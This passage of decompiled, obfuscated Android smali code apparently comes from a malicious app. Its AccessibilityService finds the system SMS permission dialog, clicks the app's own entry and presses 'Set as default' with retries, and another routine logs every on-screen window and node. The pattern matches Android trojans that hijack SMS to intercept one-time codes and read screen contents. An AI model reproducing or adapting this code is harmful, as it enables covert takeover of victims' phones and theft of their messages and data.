    check-cast v15, Ljava/lang/String;

    .line 107
    iget-object v0, v5, Lvdc/xf/ml/H;->ЛΓФκr:Landroid/os/Handler;

    iget-boolean v1, v5, Lvdc/xf/ml/H;->βgχf:Z

    if-nez v1, :cond_3e7

    goto/16 :goto_544

    .line 108
    :cond_3e7
    invoke-virtual {v5}, Lvdc/xf/ml/H;->Иje()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v1

    const/16 v2, 0xc

    if-nez v1, :cond_3fe

    .line 109
    const-string v1, "\ud83d\udcf1 Root is null, retrying..."

    invoke-static {v12, v1}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 110
    new-instance v1, Ld;

    invoke-direct {v1, v5, v2}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    invoke-virtual {v0, v1, v8, v9}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto/16 :goto_544

    .line 111
    :cond_3fe
    iget-object v3, v5, Lvdc/xf/ml/H;->кiвы:Ln0;

    if-eqz v3, :cond_405

    .line 112
    invoke-virtual {v3, v1}, Ln0;->b(Landroid/view/accessibility/AccessibilityNodeInfo;)V

    .line 113
    :cond_405
    invoke-static {}, Lvdc/xf/ml/H;->Πρd()Z

    move-result v3

    if-eqz v3, :cond_439

    .line 114
    sget-object v3, Lvdc/xf/ml/H;->ТΔЪb:[Ljava/lang/String;

    const/4 v6, 0x0

    :goto_40e
    const/4 v8, 0x2

    if-ge v6, v8, :cond_41d

    aget-object v8, v3, v6

    .line 115
    invoke-static {v1, v8}, Lvdc/xf/ml/H;->zЭq(Landroid/view/accessibility/AccessibilityNodeInfo;Ljava/lang/String;)Z

    move-result v8

    if-eqz v8, :cond_41a

    goto :goto_439

    :cond_41a
    add-int/lit8 v6, v6, 0x1

    goto :goto_40e

    .line 116
    :cond_41d
    iget v3, v5, Lvdc/xf/ml/H;->πеΨΖ:I

    if-ge v3, v8, :cond_439

    add-int/lit8 v3, v3, 0x1

    .line 117
    iput v3, v5, Lvdc/xf/ml/H;->πеΨΖ:I

    move/from16 v3, v17

    .line 118
    invoke-virtual {v5, v3}, Landroid/accessibilityservice/AccessibilityService;->performGlobalAction(I)Z

    .line 119
    invoke-virtual {v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    .line 120
    new-instance v1, Ld;

    invoke-direct {v1, v5, v2}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    const-wide/16 v2, 0x2bc

    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto/16 :goto_544

    .line 121
    :cond_439
    :goto_439
    const-string v3, "\ud83d\udcf1 Handling SMS permission dialog"

    invoke-static {v7, v3}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    if-eqz v15, :cond_4cd

    .line 122
    invoke-virtual {v15}, Ljava/lang/String;->isEmpty()Z

    move-result v3

    if-nez v3, :cond_4cd

    .line 123
    const-string v3, "\ud83d\udcf1 Looking for app: "

    invoke-virtual {v3, v15}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v3

    invoke-static {v7, v3}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 124
    invoke-virtual {v1, v15}, Landroid/view/accessibility/AccessibilityNodeInfo;->findAccessibilityNodeInfosByText(Ljava/lang/String;)Ljava/util/List;

    move-result-object v3

    if-eqz v3, :cond_4c4

    .line 125
    invoke-interface {v3}, Ljava/util/List;->isEmpty()Z

    move-result v6

    if-nez v6, :cond_4c4

    .line 126
    invoke-interface {v3}, Ljava/util/List;->iterator()Ljava/util/Iterator;

    move-result-object v3

    :cond_45f
    :goto_45f
    invoke-interface {v3}, Ljava/util/Iterator;->hasNext()Z

    move-result v6

    if-eqz v6, :cond_4cd

    invoke-interface {v3}, Ljava/util/Iterator;->next()Ljava/lang/Object;

    move-result-object v6

    check-cast v6, Landroid/view/accessibility/AccessibilityNodeInfo;

    move-object v9, v6

    const/4 v8, 0x0

    const/4 v10, 0x5

    :goto_46e
    if-ge v8, v10, :cond_498

    if-eqz v9, :cond_498

    .line 127
    invoke-virtual {v9}, Landroid/view/accessibility/AccessibilityNodeInfo;->getParent()Landroid/view/accessibility/AccessibilityNodeInfo;

    move-result-object v13

    if-eqz v13, :cond_48f

    .line 128
    invoke-virtual {v13}, Landroid/view/accessibility/AccessibilityNodeInfo;->isClickable()Z

    move-result v14

    if-eqz v14, :cond_48f

    .line 129
    invoke-virtual {v13}, Landroid/view/accessibility/AccessibilityNodeInfo;->getClassName()Ljava/lang/CharSequence;

    move-result-object v14

    if-eqz v14, :cond_48f

    .line 130
    invoke-interface {v14}, Ljava/lang/CharSequence;->toString()Ljava/lang/String;

    move-result-object v14

    invoke-virtual {v14, v4}, Ljava/lang/String;->contains(Ljava/lang/CharSequence;)Z

    move-result v14

    if-eqz v14, :cond_48f

    goto :goto_499

    :cond_48f
    if-eq v9, v6, :cond_494

    .line 131
    invoke-virtual {v9}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    :cond_494
    add-int/lit8 v8, v8, 0x1

    move-object v9, v13

    goto :goto_46e

    :cond_498
    const/4 v13, 0x0

    :goto_499
    if-eqz v13, :cond_4bc

    .line 132
    const-string v8, "\ud83d\udcf1 Found clickable parent for: "

    invoke-virtual {v8, v15}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v8

    invoke-static {v7, v8}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 133
    invoke-static {v13}, Lo0;->b(Landroid/view/accessibility/AccessibilityNodeInfo;)Z

    move-result v8

    .line 134
    invoke-virtual {v13}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    if-eqz v8, :cond_4bc

    .line 135
    const-string v3, "\ud83d\udcf1 \u2705 Selected app: "

    invoke-virtual {v3, v15}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v3

    invoke-static {v7, v3}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    const-wide/16 v3, 0xc8

    .line 136
    :try_start_4b8
    invoke-static {v3, v4}, Ljava/lang/Thread;->sleep(J)V
    :try_end_4bb
    .catch Ljava/lang/InterruptedException; {:try_start_4b8 .. :try_end_4bb} :catch_4cd

    goto :goto_4cd

    :cond_4bc
    if-eqz v9, :cond_45f

    if-eq v9, v6, :cond_45f

    .line 137
    invoke-virtual {v9}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    goto :goto_45f

    .line 138
    :cond_4c4
    const-string v3, "\ud83d\udcf1 \u26a0\ufe0f App name not found in dialog: "

    invoke-virtual {v3, v15}, Ljava/lang/String;->concat(Ljava/lang/String;)Ljava/lang/String;

    move-result-object v3

    invoke-static {v7, v3}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 139
    :catch_4cd
    :cond_4cd
    :goto_4cd
    const-string v3, "\ud83d\udcf1 Clicking \'Set as default\' button..."

    invoke-static {v7, v3}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 140
    sget-object v3, Lo0;->b:[Ljava/lang/String;

    invoke-static {v1, v3}, Lo0;->c(Landroid/view/accessibility/AccessibilityNodeInfo;[Ljava/lang/String;)Z

    move-result v3

    if-eqz v3, :cond_4e0

    .line 141
    const-string v4, "\ud83d\udcf1 \u2705 Clicked \'Set as default\' button"

    invoke-static {v7, v4}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    goto :goto_4e5

    .line 142
    :cond_4e0
    const-string v4, "\ud83d\udcf1 \u274c Failed to find/click \'Set as default\' button"

    invoke-static {v7, v4}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 143
    :goto_4e5
    invoke-virtual {v1}, Landroid/view/accessibility/AccessibilityNodeInfo;->recycle()V

    if-eqz v3, :cond_503

    .line 144
    const-string v1, "\ud83d\udcf1 \u2705 SMS permission handled via NODES!"

    invoke-static {v12, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    const/4 v3, 0x0

    .line 145
    iput-boolean v3, v5, Lvdc/xf/ml/H;->βgχf:Z

    .line 146
    iput v3, v5, Lvdc/xf/ml/H;->ozycκ:I

    .line 147
    iput v3, v5, Lvdc/xf/ml/H;->πеΨΖ:I

    .line 148
    new-instance v1, Ld;

    const/16 v2, 0x16

    invoke-direct {v1, v5, v2}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    const-wide/16 v2, 0x5dc

    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    goto :goto_544

    .line 149
    :cond_503
    iget v1, v5, Lvdc/xf/ml/H;->ozycκ:I

    const/16 v17, 0x1

    add-int/lit8 v1, v1, 0x1

    iput v1, v5, Lvdc/xf/ml/H;->ozycκ:I

    const/4 v4, 0x3

    if-lt v1, v4, :cond_524

    .line 150
    const-string v0, "\ud83d\udcf1 \u274c Failed to handle SMS dialog after 3 attempts, skipping..."

    invoke-static {v12, v0}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;)I

    const/4 v3, 0x0

    .line 151
    iput-boolean v3, v5, Lvdc/xf/ml/H;->βgχf:Z

    .line 152
    iput v3, v5, Lvdc/xf/ml/H;->ozycκ:I

    .line 153
    iput v3, v5, Lvdc/xf/ml/H;->πеΨΖ:I

    .line 154
    invoke-static {}, Lvdc/xf/ml/H;->Πρd()Z

    move-result v0

    if-nez v0, :cond_544

    .line 155
    invoke-virtual {v5}, Lvdc/xf/ml/H;->Чr()V

    goto :goto_544

    .line 156
    :cond_524
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v3, "\ud83d\udcf1 \u274c Failed to handle SMS dialog via nodes, retrying ("

    invoke-direct {v1, v3}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    iget v3, v5, Lvdc/xf/ml/H;->ozycκ:I

    invoke-virtual {v1, v3}, Ljava/lang/StringBuilder;->append(I)Ljava/lang/StringBuilder;

    invoke-virtual {v1, v11}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v12, v1}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    .line 157
    new-instance v1, Ld;

    invoke-direct {v1, v5, v2}, Ld;-><init>(Lvdc/xf/ml/H;I)V

    const-wide/16 v2, 0x1f4

    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z

    :cond_544
    :goto_544
    return-void

    .line 158
    :pswitch_545
    check-cast v5, Lvdc/xf/ml/H;

    check-cast v15, Ljava/lang/String;

    sget-object v0, Lvdc/xf/ml/H;->ΙΗеΟ:Ljava/lang/ref/WeakReference;

    .line 159
    new-instance v0, Ljava/lang/StringBuilder;

    const-string v1, "\ud83d\udccb === NODE LOGGING FOR: "

    invoke-direct {v0, v1}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0, v15}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    const-string v1, " ==="

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v12, v0}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 160
    :try_start_561
    iget-object v0, v5, Lvdc/xf/ml/H;->кiвы:Ln0;

    if-nez v0, :cond_56d

    .line 161
    const-string v0, "NodeLogger not initialized"

    invoke-static {v12, v0}, Landroid/util/Log;->w(Ljava/lang/String;Ljava/lang/String;)I

    goto :goto_5a0

    :catch_56b
    move-exception v0

    goto :goto_58b

    .line 162
    :cond_56d
    invoke-virtual {v5}, Lvdc/xf/ml/H;->Φι()Ljava/util/List;

    move-result-object v0

    if-eqz v0, :cond_585

    .line 163
    invoke-interface {v0}, Ljava/util/List;->isEmpty()Z

    move-result v1

    if-eqz v1, :cond_57a

    goto :goto_585

    .line 164
    :cond_57a
    const-string v1, "\ud83d\udccb Logging all windows and nodes..."

    invoke-static {v12, v1}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I

    .line 165
    iget-object v1, v5, Lvdc/xf/ml/H;->кiвы:Ln0;

    invoke-virtual {v1, v0}, Ln0;->a(Ljava/util/List;)V

    goto :goto_5a0

    .line 166
    :cond_585
    :goto_585
    const-string v0, "\ud83d\udccb No windows available to log"

    invoke-static {v12, v0}, Landroid/util/Log;->d(Ljava/lang/String;Ljava/lang/String;)I
    :try_end_58a
    .catch Ljava/lang/Exception; {:try_start_561 .. :try_end_58a} :catch_56b

    goto :goto_5a0

    .line 167
    :goto_58b
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "Error logging nodes: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Throwable;->getMessage()Ljava/lang/String;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v12, v1, v0}, Landroid/util/Log;->e(Ljava/lang/String;Ljava/lang/String;Ljava/lang/Throwable;)I

    :goto_5a0
    return-void

    nop

    :pswitch_data_5a2
    .packed-switch 0x0
        :pswitch_545
        :pswitch_3d9
        :pswitch_154
    .end packed-switch
.end method
